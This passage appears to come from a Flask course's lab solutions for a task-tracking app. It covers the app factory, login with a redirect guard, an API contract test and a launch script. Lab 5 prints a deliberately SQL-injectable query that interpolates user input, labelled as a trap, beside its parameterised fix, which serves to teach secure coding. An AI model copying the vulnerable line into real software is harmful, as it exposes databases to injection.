        return redirect(url_for("index"))                    # PRG
    return render_template("new.html", task={})
```

## Lab 5 — the vulnerable line and the fix

```
# Vulnerable (for the trap only — never ship):
db.execute(f"SELECT title, status FROM task WHERE title LIKE '%{q}%'")
 
# Fixed:
db.execute("SELECT title, status FROM task WHERE title LIKE ?",
           (f"%{q}%",))
```

## Lab 6 — factory and registration

```
def create_app(test_config=None):
    app = Flask(__name__, instance_relative_config=True)
    app.config.from_mapping(SECRET_KEY="dev-change-me",
                            DATABASE=os.path.join(app.instance_path,
                                                  "taskpilot.sqlite"))
    if test_config is None:
        app.config.from_pyfile("config.py", silent=True)
    else:
        app.config.from_mapping(test_config)
    os.makedirs(app.instance_path, exist_ok=True)
 
    from . import db, auth, tasks
    db.init_app(app)
    app.register_blueprint(auth.bp)
    app.register_blueprint(tasks.bp)
    return app
```

## Lab 7 — login core and the guard

```
@bp.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        username = (request.form.get("username") or "").strip()
        password = request.form.get("password") or ""
        row = get_db().execute(
            "SELECT * FROM user WHERE username = ?", (username,)).fetchone()
        if row is not None and check_password_hash(row["password_hash"], password):
            session.clear()
            session["user_id"] = int(row["id"])
            return redirect(_safe_next(request.args.get("next")))
        flash("Incorrect username or password.", "error")
    return render_template("auth/login.html")
 
 
def _safe_next(target):
    if target and target.startswith("/") and not target.startswith("//"):
        return target
    return url_for("tasks.index")
```

## Lab 8 — one contract test, in full

```
def test_create_returns_201_with_location(client, auth):
    auth.register()
    response = client.post(
        "/api/v1/tasks",
        json={"title": "Contract smoke test", "priority": 1},
    )
    assert response.status_code == 201
    assert response.headers["Location"].startswith("/api/v1/tasks/")
    body = response.get_json()
    assert body["data"]["title"] == "Contract smoke test"
    assert body["data"]["priority"] == 1
```

## Lab 9 — the corrected launch

```
#!/usr/bin/env bash
# launch.sh — corrected
export SECRET_KEY="$(python -c 'import secrets; print(secrets.token_hex(32))')"
pip install -r requirements.txt gunicorn
gunicorn -w 4 -b 127.0.0.1:8000 "taskpilot:create_app()"
# TLS terminates at the reverse proxy in front of 127.0.0.1:8000
# backup: sqlite3 instance/taskpilot.sqlite "VACUUM INTO 'backups/$(date +%F).sqlite'"
```

Compare your solutions against `app/` for the full versions with comments, error handling, and the tests that pin them. Where your version differs, decide deliberately which behavior is correct — that comparison is itself excellent practice, and the debugging challenges in the previous section reuse exactly these files.
